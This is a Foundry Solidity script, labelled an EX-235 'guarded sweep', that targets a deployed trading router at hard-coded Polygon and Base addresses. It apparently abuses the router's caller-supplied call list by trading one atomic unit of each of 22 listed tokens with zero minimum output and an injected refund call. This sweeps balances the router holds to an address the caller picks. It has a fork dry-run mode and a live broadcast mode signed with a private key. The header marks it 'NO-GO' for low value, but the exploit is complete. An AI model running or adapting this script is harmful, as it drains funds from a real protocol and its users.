// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Script.sol";
import "forge-std/StdCheats.sol";

interface IERC20S {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface ISoheilRouterS {
    struct Call {
        address target;
        uint256 value;
        address approveToken;
        uint256 approveAmount;
        bytes data;
    }
    struct Trade {
        bytes32 requestId;
        address tokenIn;
        uint256 amountIn;
        address tokenOut;
        uint256 minOut;
        address recipient;
        address integrator;
        uint16 integratorBps;
        uint16 maxSoheilBps;
        Call[] calls;
    }
    function trade(Trade calldata t) external payable;
}


/// @dev Dry-run caller used only in simulation; receives planted 1-unit tokens and calls trade().
contract EX235DryCaller {
    address constant ROUTER = 0x54EbB98508978fdF2464345f21594162617CDFa1;
    bytes4 constant REFUND = 0x12210e8a;
    function doTrade(address tokenIn, address tokenOut, address target, address recipient) external {
        ISoheilRouterS.Call[] memory calls = new ISoheilRouterS.Call[](1);
        calls[0] = ISoheilRouterS.Call({target: target, value: 0, approveToken: address(0), approveAmount: 0, data: abi.encodePacked(REFUND)});
        IERC20S(tokenIn).approve(ROUTER, type(uint256).max);
        ISoheilRouterS(ROUTER).trade(ISoheilRouterS.Trade({
            requestId: bytes32(0), tokenIn: tokenIn, amountIn: 1, tokenOut: tokenOut, minOut: 0,
            recipient: recipient, integrator: address(0), integratorBps: 0, maxSoheilBps: 10, calls: calls
        }));
    }
    receive() external payable {}
}

/// @title EX-235 guarded sweep script — NO-GO dust package (all-in net < $5).
/// Env: RPC_URL, RECIPIENT, PRIVATE_KEY (broadcast only), DRY_RUN (default true).
/// Dry-run uses Foundry fork cheatcodes to plant 1 atomic unit of each token and simulate
/// the exact trade() calls. On live broadcast the sender MUST already hold >=1 atomic unit
/// of each token to be swept (script skips zero-balance tokens) and approve is done here.
contract EX235Sweep is Script, StdCheats {
    address constant ROUTER = 0x54EbB98508978fdF2464345f21594162617CDFa1;
    address constant REFUND_TARGET_POLY = 0x68b3465833fb72A70ecDF485E0e4C7bD8665Fc45;
    address constant REFUND_TARGET_BASE = 0x2626664c2603336E57B271c5C0b26F421741e481;
    bytes4 constant REFUND = 0x12210e8a;

    address constant WMATIC = 0x0d500B1d8E8eF31E21C99d1Db9A6444d3ADf1270;
    address constant WETH_BASE = 0x4200000000000000000000000000000000000006;
    address constant CLAUDE = 0xA8DEF24B9e5cF402E14D6f94e2e460499377d3aa;

    function _polygonTokens() internal pure returns (address[21] memory t) {
        t = [
            0x49182D15424263c042bF0b1307B0FDCA5ADAdb05,
            0x2F308F446f8a24Bd488d072259028Ee6eAd4Ef3e,
            0x5F1111332f3c830d08eCe1aAccaEF5C083Fa02A1,
            0x74d7f2e15d68bF59754B6a09A0E15a33E77CEE45,
            0xfB106B267d23A037893509E361275DCea6f55266,
            0x9C85F3c7dCbBbDd7406aa2c4E290755D28977f4D,
            0xeec2e6F8bBe410Ec8Bc9F557A4930Ccc9aed1DE7,
            0xeF038eC5E60Ce4Be1BEF13d04D61e5Ab16ab10C7,
            0x45850FDC1cb2d1857b6b898C8a17074DAEBF9fd1,
            0xC7151B6888dd6EdD2e99af41b50A8a7090FF3B18,
            0xEB7aC98e4FfF85FaBA8EcAa10d0DED182b3294af,
            0x309455eF4f1a039ef7Befd8EfB3ECc4121897987,
            0xE9E58a332C63385146f9B5CaFd90318895Aa592F,
            0x111fB71a5c70435865e6fb190A7e79D89C4A1111,
            0xc5FF318FA036E36A411CeE236b8B7722d3d43867,
            0x1Dd051CDb0e60e28ddc47EA2278285E43F4Df681,
            0x7708BA0db501926e5444CbeDa8ed5b86EC98795f,
            0xAAA68b730Ae494E869865c647364DA18B01c9000,
            0x7863Fa88c4083e3DAa569c4431FE2Ab6b8deBB1b,
            0x62333C40f3dadcF11Ef71943e5a10Eaa6c69f225,
            0xC098fF539Aa6354860D3D26753c673217B258D68
        ];
    }

    function _tradeAs(address tokenIn, address tokenOut, address target, address recipient) internal {
        ISoheilRouterS.Call[] memory calls = new ISoheilRouterS.Call[](1);
        calls[0] = ISoheilRouterS.Call({
            target: target, value: 0, approveToken: address(0), approveAmount: 0, data: abi.encodePacked(REFUND)
        });
        IERC20S(tokenIn).approve(ROUTER, type(uint256).max);
        ISoheilRouterS(ROUTER).trade(ISoheilRouterS.Trade({
            requestId: bytes32(0), tokenIn: tokenIn, amountIn: 1, tokenOut: tokenOut, minOut: 0,
            recipient: recipient, integrator: address(0), integratorBps: 0, maxSoheilBps: 10, calls: calls
        }));
    }

    function run() external {
        bool dry = vm.envOr("DRY_RUN", true);
        string memory rpc = vm.envString("RPC_URL");
        require(bytes(rpc).length > 0, "RPC_URL empty");
        address recipient = vm.envAddress("RECIPIENT");
        require(recipient != address(0), "RECIPIENT zero");
        uint256 chainId = block.chainid;
        require(chainId == 137 || chainId == 8453, "unsupported chain: expected Polygon 137 or Base 8453");

        if (dry) {
            EX235DryCaller caller = new EX235DryCaller();
            if (chainId == 137) {
                address[21] memory toks = _polygonTokens();
                for (uint256 i; i < 21; i++) {
                    deal(toks[i], address(caller), 1);
                    caller.doTrade(toks[i], WMATIC, REFUND_TARGET_POLY, recipient);
                }
            } else {
                deal(CLAUDE, address(caller), 1);
                caller.doTrade(CLAUDE, WETH_BASE, REFUND_TARGET_BASE, recipient);
            }
        } else {
            uint256 pk = vm.envUint("PRIVATE_KEY");
            address sender = vm.addr(pk);
            uint256 sent;
            vm.startBroadcast(pk);
            if (chainId == 137) {
                address[21] memory toks = _polygonTokens();
                for (uint256 i; i < 21; i++) {
                    if (IERC20S(toks[i]).balanceOf(sender) > 0) {
                        _tradeAs(toks[i], WMATIC, REFUND_TARGET_POLY, recipient);
                        sent++;
                    }
                }
            } else {
                if (IERC20S(CLAUDE).balanceOf(sender) > 0) {
                    _tradeAs(CLAUDE, WETH_BASE, REFUND_TARGET_BASE, recipient);
                    sent++;
                }
            }
            vm.stopBroadcast();
            require(sent > 0, "sender holds 0 target tokens; acquire >=1 atomic unit before broadcast");
        }
    }
}
